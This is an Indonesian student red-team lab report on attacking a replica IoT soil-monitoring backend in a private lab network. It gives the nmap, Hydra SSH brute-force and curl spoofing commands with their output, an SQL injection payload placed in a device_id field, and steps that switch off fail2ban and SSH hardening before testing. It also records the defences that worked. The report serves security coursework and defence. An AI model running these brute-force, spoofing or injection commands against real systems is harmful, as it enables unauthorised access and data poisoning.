# Red Team Attack Plan (Fase 2)

**Kelompok:** Kelompok 9 - Kelas B
**Attacker Node:** CyberOps Workstation (`192.168.9.10`)
**Target Node Replika:** Ubuntu Server - Smart Soil Monitoring Backend (`192.168.9.70`)
**Monitoring Node:** Security Onion (`192.168.9.90`)

---

## Daftar Skenario Serangan Fase 2

Rencana pengujian ini mencakup **3 skenario dari 3 kategori berbeda** yang menyasar komponen spesifik pada replika backend **Smart Soil Monitoring Tanaman Kopi**:

|  No   | Kategori (Bagian IX)         | Nama Skenario & Teknik                                                                                                                  | Tools Eksplisit                    | Target pada Node Replika                                         | Relevansi dengan Tech Stack Proyek IoT                                                                                                         |
| :---: | :--------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------- | :--------------------------------- | :--------------------------------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------- |
| **1** | **Reconnaissance**           | **Service & Database Port Enumeration:** Pemindaian port terbuka, _banner grabbing_, dan _OS fingerprinting_.                            | `nmap`, `Wireshark`                | IP Target Node (`Port 1-10000`, fokus pada `22`, `5000`, `5432`) | Menguji apakah database PostgreSQL (replika Supabase) ikut terekspos ke jaringan publik/lokal selain port HTTP API.                            |
| **2** | **Exploitation / Akses**     | **SSH Credential Brute-Force:** Percobaan login berulang menggunakan daftar password umum terhadap akun server.                          | `Hydra`, `Nmap NSE` (`ssh-brute`)  | Layanan OpenSSH (`Port 22/tcp`) pada Target Node                 | Server Cloud backend yang dikelola dari jarak jauh rentan diambil alih apabila masih mengizinkan autentikasi password lemah.                   |
| **3** | **Web / API / Protokol IoT** | **IoT Telemetry Spoofing & Malformed Input Injection:** Pengiriman data kelembaban/pH tanah palsu tanpa otorisasi & injeksi payload pada endpoint API. | `curl`, `OWASP ZAP` / `Burp Suite` | Endpoint HTTP REST API `POST /api/telemetry` (`Port 5000/tcp`)   | Karena ESP32 mengirim telemetri via HTTP ke server cloud, ketiadaan validasi token & input memungkinkan _data poisoning_ pada data lahan kopi. |

---

## Hasil Aktual vs Harapan

Bagian ini memenuhi ketentuan Bagian VIII panduan: ringkasan skenario serangan **termasuk tools dan hasil yang diharapkan vs aktual**.

| No | Hasil yang Diharapkan (Baseline) | Hasil yang Diharapkan (Hardened) | **Hasil Aktual** |
| :---: | :--- | :--- | :--- |
| 1 | Port `22`, `5000`, `5432` terlihat terbuka | `5432` tertutup/filtered oleh `ufw` | **Sesuai harapan.** `5432 filtered`, `22 open`, `5000 closed` (tidak ada proses listen). Alert `ET SCAN` **tidak muncul** karena Snort tidak berjalan. |
| 2 | Hydra dapat menguji ratusan kombinasi password | Ditolak oleh _SSH Key-Only Auth_ & IP diblokir `fail2ban` | **Sesuai harapan.** Baseline: `1 valid password found` untuk akun `kel9`. Hardened: `Permission denied (publickey)` dan `fail2ban` memblokir `192.168.9.10`. |
| 3 | Data palsu/ekstrem masuk ke PostgreSQL & tampil di Dashboard | Ditolak `401`/`422` & tercatat di `soil_security.log` | **Sesuai harapan.** Baseline `201 Created` + baris `id=59`; hardened `401`, `422`, dan `201` untuk data sah, semuanya tercatat. |

### Ringkasan Angka

| Metrik | Baseline | Hardened |
| :--- | :--- | :--- |
| Telemetri palsu diterima | `201 Created` | `401` (tanpa token) / `422` (nilai mustahil) |
| Baris data palsu di DB | 1 baris (`id=59`) | 0 baris baru |
| Jejak audit | tidak ada | 3 entri kategori di `soil_security.log` |
| Port basis data terjangkau | ya (`5432`) | tidak (`filtered`) |
| Alert NIDS | tidak ada | tidak ada (Snort tidak berjalan) |

---

## Detail Langkah Eksekusi per Skenario

### Skenario 1: Service & Database Port Enumeration (Reconnaissance)

**Perintah Eksekusi (Attacker Node):**

```bash
sudo nmap -sV -sC -O -p 22,80,5000,5432 192.168.9.70
```

**Output aktual (hardened):**

```
PORT      STATE     SERVICE     VERSION
22/tcp    open      ssh         OpenSSH 10.2p1 Ubuntu 2ubuntu3.8
80/tcp    filtered  http
5000/tcp  closed    upnp
5432/tcp  filtered  postgresql
MAC Address: 08:00:27:E8:07:4A (Oracle VirtualBox virtual NIC)
OS: Linux 5.0 - 5.14
Nmap done: 1 IP address (1 host up) scanned in 11.08 seconds
```

**Interpretasi:** status `filtered` (bukan `closed`) menandakan paket di-*drop* — tanda khas firewall `ufw` aktif. `5000 closed` berarti target mengirim RST karena belum ada layanan yang *listen*.

**Rencana Deteksi Blue Team:** Memantau alert `ET SCAN Potential SSH Scan` dan `ET SCAN Nmap Scripting Engine` pada Security Onion.
**Realisasi:** **tidak ada alert**. `nsm_sensor_ps-status` hanya menampilkan `ossec_agent`; proses Snort dan Zeek tidak berjalan.

### Skenario 2: SSH Credential Brute-Force (Exploitation / Akses)

**Perintah Eksekusi (Attacker Node):**

```bash
hydra -l kel9 -P ~/pw_kel9.txt ssh://192.168.9.70 -t 4 -V
```

**Prasyarat baseline** (pada target, sebelum pengujian):

```bash
sudo sed -i 's/^PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config
sudo systemctl stop fail2ban
sudo systemctl restart ssh
```

**Status eksekusi:** **sudah dijalankan** pada kondisi baseline (kontrol A1–A3 dinonaktifkan sementara, snapshot `pre-hydra` dibuat sebelum pengujian dan dipulihkan sesudahnya).

**Hasil aktual (baseline):**

```
Hydra v9.7 starting at 2026-11-29 23:02:46
[DATA] attacking ssh://192.168.9.70:22/
[ATTEMPT] target 192.168.9.70 - login "kel9" - pass "admin"    - 1 of 5
[ATTEMPT] target 192.168.9.70 - login "kel9" - pass "password" - 2 of 5
[ATTEMPT] target 192.168.9.70 - login "kel9" - pass "123"      - 3 of 5
[22][ssh] host: 192.168.9.70   login: kel9   password: <ditemukan>
1 of 1 target successfully completed, 1 valid password found
Hydra finished at 2026-11-29 23:02:50
```

**Bukti pendukung:** `s2_t1_hydra_attack.png` (keluaran Hydra), `s2_t2_auth_log.png` (`Failed password` berulang dari `192.168.9.10`), `s2_t3_fail2ban_ban.png` (`Banned IP list: 192.168.9.10`).

**Rencana Deteksi Blue Team:** Memantau lonjakan `Failed password` pada `/var/log/auth.log` dan alert brute-force di Security Onion.

### Skenario 3: IoT Telemetry Spoofing & Input Injection (Web / API / Protokol IoT)

**Perintah Eksekusi Spoofing Tanpa Token & Nilai Ekstrem (Attacker Node):**

```bash
curl -i -X POST http://192.168.9.70:5000/api/telemetry \
  -H "Content-Type: application/json" \
  -d '{"device_id":"ESP32-PALSU-99","soil_moisture":999.9,"soil_ph":-50.0,"temperature":500.0}'
```

**Output aktual baseline:** `HTTP/1.1 201 CREATED` · `{"status":"saved (unverified)"}`

**Perintah Eksekusi Uji Injeksi Payload pada `device_id` (kondisi hardened):**

```bash
curl -i -X POST http://192.168.9.70:5000/api/telemetry \
  -H "Content-Type: application/json" \
  -H "X-API-Key: <token-dari-.env>" \
  -d '{"device_id":"ESP32-01'\'' OR 1=1;--","soil_moisture":60.0,"soil_ph":6.5,"temperature":25.0}'
```

**Ekspektasi yang perlu dikoreksi:** setelah Kontrol C3 memakai *parameterized query*, payload `' OR 1=1;--` **tidak akan berhasil melakukan injeksi SQL**. Nilai tersebut diperlakukan sebagai string biasa pada kolom `device_id`. Karena itu hasil yang benar adalah **"injection dicegah"**, bukan **"injection berhasil"**. Menuliskannya sebagai keberhasilan SQLi adalah klaim yang tidak dapat dipertahankan.

**Hasil verifikasi aktual:**

| Ulangan | Status | Kategori log |
| :--- | :---: | :--- |
| Tanpa token | `401 Unauthorized` | `UNAUTHORIZED_ACCESS` |
| Token valid + nilai ekstrem | `422 Unprocessable Entity` | `ANOMALY_INPUT` |
| Token valid + nilai wajar | `201 Created` | `TELEMETRY_OK` |

**Rencana Deteksi Blue Team:** Memeriksa log aplikasi `soil_security.log` untuk entri `UNAUTHORIZED_ACCESS` dan `ANOMALY_INPUT`, serta memantau trafik HTTP POST berstatus `401`/`422` pada Security Onion.
**Realisasi:** `soil_security.log` **berhasil** mencatat ketiga kategori. Pemantauan HTTP pada Security Onion **tidak dapat dilakukan** karena Zeek tidak menghasilkan `http.log`.

---

## Catatan Opsec untuk Red Team

1. **Jangan menuliskan token asli di dokumen publik.** Nilai `X-API-Key` diambil dari `.env` pada target dan tidak dicantumkan pada berkas mana pun di repository ini.
2. **Matikan `fail2ban` sebelum pengujian Hydra**, lalu hidupkan kembali. Tanpa itu, IP penyerang diblokir setelah tiga percobaan.
3. **Simpan bukti sebelum mitigasi diterapkan.** Setelah `app.py` aktif, payload baseline tidak dapat direproduksi tanpa memulihkan snapshot.
4. **Selalu jalankan ulangan dengan data sah.** Ini membedakan "serangan digagalkan" dari "layanan dimatikan".
